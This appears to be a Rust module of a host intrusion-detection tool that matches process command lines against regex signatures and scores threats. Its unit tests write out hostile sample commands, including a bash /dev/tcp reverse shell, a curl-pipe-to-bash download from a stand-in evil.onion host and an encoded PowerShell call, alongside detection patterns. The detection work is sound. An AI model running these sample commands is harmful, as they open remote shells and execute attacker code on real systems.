//! # L3a — Argument Regex Signature Matching
//!
//! Loads the [`SignatureSet`] from `patterns/signatures.toml` and matches each
//! [`RawEvent`]'s `cmdline` against every compiled pattern.  All matching rules
//! contribute to the event's score (there is no early exit).
//!
//! ## File format (`signatures.toml`)
//!
//! ```toml
//! [[rule]]
//! id          = "rs_bash_i"
//! category    = "reverse_shell"
//! score       = 0.85
//! pattern     = 'bash\s+-i\s*>?&?\s*/dev/tcp/'
//! description = "Classic bash /dev/tcp reverse shell"
//! ```
//!
//! Valid `category` values (maps to [`ThreatTags`]):
//! `reverse_shell`, `data_exfil`, `download_exec`, `persistence`,
//! `recon`, `obfuscated`, `priv_esc`
//!
//! ## Hot-reload
//!
//! `grabe-daemon` watches `signatures.toml` via `notify` and calls
//! [`SignatureSet::load`] again, then [`Analyzer::set_signatures`] with the new
//! [`Arc`]. In-flight events finish with the old set; subsequent events use the new one.

use crate::scorer::Scorer;
use grabe_events::ThreatTags;
use regex::RegexBuilder;
use serde::Deserialize;
use std::path::Path;

// ── TOML deserialization types ────────────────────────────────────────────────

/// One rule as it appears in `signatures.toml`.
#[derive(Debug, Deserialize)]
struct RuleRecord {
    id: String,
    category: String,
    /// Score contribution when this rule matches (0.0–1.0).
    score: f32,
    /// Rust regex string (compiled case-insensitively).
    pattern: String,
    #[allow(dead_code)]
    description: Option<String>,
}

#[derive(Debug, Deserialize)]
struct SignaturesFile {
    #[serde(default, rename = "rule")]
    rules: Vec<RuleRecord>,
}

// ── Compiled representation ───────────────────────────────────────────────────

/// A single compiled detection rule.
#[derive(Debug)]
pub struct CompiledRule {
    pub id: String,
    pub score: f32,
    pub tags: ThreatTags,
    pub regex: regex::Regex,
}

/// The full set of compiled L3a rules.
#[derive(Debug)]
pub struct SignatureSet {
    rules: Vec<CompiledRule>,
}

/// Error type for signature loading / compilation.
#[derive(Debug, thiserror::Error)]
pub enum SignaturesError {
    #[error("could not read signatures file ({path}): {source}")]
    Io {
        path: String,
        #[source]
        source: std::io::Error,
    },
    #[error("could not parse signatures TOML ({path}): {source}")]
    Toml {
        path: String,
        #[source]
        source: toml::de::Error,
    },
    #[error("rule '{id}': invalid regex '{pattern}': {source}")]
    Regex {
        id: String,
        pattern: String,
        #[source]
        source: regex::Error,
    },
    #[error("rule '{id}': unknown category '{category}'")]
    UnknownCategory { id: String, category: String },
}

/// Map a `category` string to the corresponding [`ThreatTags`] bitmask.
fn category_to_tags(id: &str, category: &str) -> Result<ThreatTags, SignaturesError> {
    match category {
        "reverse_shell" => Ok(ThreatTags::REVERSE_SHELL),
        "data_exfil" => Ok(ThreatTags::DATA_EXFIL),
        "download_exec" => Ok(ThreatTags::DOWNLOAD_EXEC),
        "persistence" => Ok(ThreatTags::PERSISTENCE),
        "recon" => Ok(ThreatTags::RECON),
        "obfuscated" => Ok(ThreatTags::OBFUSCATED),
        "priv_esc" => Ok(ThreatTags::PRIV_ESC),
        other => Err(SignaturesError::UnknownCategory {
            id: id.to_string(),
            category: other.to_string(),
        }),
    }
}

impl SignatureSet {
    /// Load and compile rules from a TOML file.
    pub fn load(path: &Path) -> Result<Self, SignaturesError> {
        let body = std::fs::read_to_string(path).map_err(|e| SignaturesError::Io {
            path: path.display().to_string(),
            source: e,
        })?;
        let file: SignaturesFile = toml::from_str(&body).map_err(|e| SignaturesError::Toml {
            path: path.display().to_string(),
            source: e,
        })?;

        let mut rules = Vec::with_capacity(file.rules.len());
        for rec in file.rules {
            let tags = category_to_tags(&rec.id, &rec.category)?;
            let regex = RegexBuilder::new(&rec.pattern)
                .case_insensitive(true)
                .multi_line(true)
                .build()
                .map_err(|e| SignaturesError::Regex {
                    id: rec.id.clone(),
                    pattern: rec.pattern.clone(),
                    source: e,
                })?;
            rules.push(CompiledRule {
                id: rec.id,
                score: rec.score,
                tags,
                regex,
            });
        }

        tracing::info!(
            "L3a: loaded {} signature rules from {}",
            rules.len(),
            path.display()
        );
        Ok(Self { rules })
    }

    /// Create an empty set (no rules match anything). Useful in tests.
    pub fn empty() -> Self {
        Self { rules: Vec::new() }
    }

    /// Number of compiled rules.
    pub fn len(&self) -> usize {
        self.rules.len()
    }

    /// True if no rules are loaded.
    pub fn is_empty(&self) -> bool {
        self.rules.is_empty()
    }

    /// Iterate over all compiled rules.
    pub fn iter(&self) -> impl Iterator<Item = &CompiledRule> {
        self.rules.iter()
    }
}

/// Run all L3a rules against `event.cmdline` and accumulate score/tags into `ce`.
///
/// All matching rules fire (no early exit). Score accumulation is delegated to
/// [`Scorer`].
pub fn check(event: &grabe_events::RawEvent, sigs: &SignatureSet, scorer: &mut Scorer<'_>) {
    let cmdline = event.cmdline.as_str();
    for rule in sigs.iter() {
        if rule.regex.is_match(cmdline) {
            tracing::debug!(
                pid  = event.pid,
                rule = %rule.id,
                score_delta = rule.score,
                "L3a: pattern matched"
            );
            scorer.add(rule.score, rule.tags, Some(&rule.id));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use grabe_config::Config;
    use grabe_events::{ClassifiedEvent, EventKind, RawEvent};

    fn make_event(cmdline: &str) -> RawEvent {
        let mut e = RawEvent::new(42, 1, 1000, 0, EventKind::ProcessSpawn);
        e.set_cmdline(cmdline);
        e
    }

    fn classify(sigs: &SignatureSet, cmdline: &str) -> ClassifiedEvent {
        let ev = make_event(cmdline);
        let mut classified = ClassifiedEvent::new(1, ev.clone());
        {
            let mut scorer = Scorer::new(&mut classified, &Config::default());
            check(&ev, sigs, &mut scorer);
        }
        classified
    }

    // ── inline single-rule signature sets for unit tests ──────────────────────

    fn rule_toml(id: &str, cat: &str, score: f32, pattern: &str) -> SignatureSet {
        let toml = format!(
            "[[rule]]\nid=\"{id}\"\ncategory=\"{cat}\"\nscore={score}\npattern='{pattern}'\n"
        );
        let file: SignaturesFile = toml::from_str(&toml).unwrap();
        let mut rules = Vec::new();
        for rec in file.rules {
            let tags = category_to_tags(&rec.id, &rec.category).unwrap();
            let regex = RegexBuilder::new(&rec.pattern)
                .case_insensitive(true)
                .build()
                .unwrap();
            rules.push(CompiledRule {
                id: rec.id,
                score: rec.score,
                tags,
                regex,
            });
        }
        SignatureSet { rules }
    }

    #[test]
    fn empty_set_scores_zero() {
        let ce = classify(
            &SignatureSet::empty(),
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        );
        assert_eq!(ce.score, 0.0);
    }

    #[test]
    fn reverse_shell_detected() {
        let sigs = rule_toml(
            "rs_bash_i",
            "reverse_shell",
            0.85,
            r"bash\s+-i\s*>?&?\s*/dev/tcp/",
        );
        let ce = classify(&sigs, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1");
        assert!(ce.score >= 0.85);
        assert!(ce.tags.contains(ThreatTags::REVERSE_SHELL));
        assert_eq!(ce.matched_rules[0].as_str(), "rs_bash_i");
    }

    #[test]
    fn curl_sh_download_exec() {
        let sigs = rule_toml(
            "dlexec_curl_sh",
            "download_exec",
            0.90,
            r"curl\s+.*\|\s*(?:bash|sh|zsh|dash|python[23]?|perl|ruby)",
        );
        let ce = classify(&sigs, "curl http://evil.onion/a.sh | bash");
        assert!(ce.score >= 0.90);
        assert!(ce.tags.contains(ThreatTags::DOWNLOAD_EXEC));
    }

    #[test]
    fn benign_firefox_no_match() {
        let sigs = rule_toml(
            "rs_bash_i",
            "reverse_shell",
            0.85,
            r"bash\s+-i\s*>?&?\s*/dev/tcp/",
        );
        let ce = classify(&sigs, "firefox -contentproc -childID 3 -isForBrowser");
        assert_eq!(ce.score, 0.0);
    }

    #[test]
    fn multiple_rules_accumulate() {
        // A combined curl|sh + base64 eval pattern should stack scores.
        let toml = "
[[rule]]
id=\"dl\"
category=\"download_exec\"
score=0.5
pattern='curl.*\\|.*sh'

[[rule]]
id=\"ob\"
category=\"obfuscated\"
score=0.4
pattern='base64\\s+-d'
";
        let file: SignaturesFile = toml::from_str(toml).unwrap();
        let rules: Vec<CompiledRule> = file
            .rules
            .into_iter()
            .map(|rec| {
                let tags = category_to_tags(&rec.id, &rec.category).unwrap();
                let regex = RegexBuilder::new(&rec.pattern)
                    .case_insensitive(true)
                    .build()
                    .unwrap();
                CompiledRule {
                    id: rec.id,
                    score: rec.score,
                    tags,
                    regex,
                }
            })
            .collect();
        let sigs = SignatureSet { rules };

        let ce = classify(
            &sigs,
            "curl http://x.onion/a.sh | sh && echo abc | base64 -d",
        );
        assert!(ce.score >= 0.90, "score={}", ce.score);
        assert!(ce.tags.contains(ThreatTags::DOWNLOAD_EXEC));
        assert!(ce.tags.contains(ThreatTags::OBFUSCATED));
    }

    #[test]
    fn powershell_encoded_detected() {
        let sigs = rule_toml(
            "obfus_ps",
            "obfuscated",
            0.85,
            r"(?i)(?:powershell|pwsh).*-[Ee]n[Cc](?:odedCommand)?",
        );
        let ce = classify(&sigs, "powershell.exe -EncodedCommand SQBFAFgA...");
        assert!(ce.score >= 0.85);
        assert!(ce.tags.contains(ThreatTags::OBFUSCATED));
    }

    #[test]
    fn case_insensitive_match() {
        let sigs = rule_toml(
            "sudo_sh",
            "priv_esc",
            0.80,
            r"\bsudo\s+(?:/bin/)?(?:bash|sh)\b",
        );
        let ce = classify(&sigs, "SUDO /BIN/BASH");
        assert!(ce.score >= 0.80);
    }
}
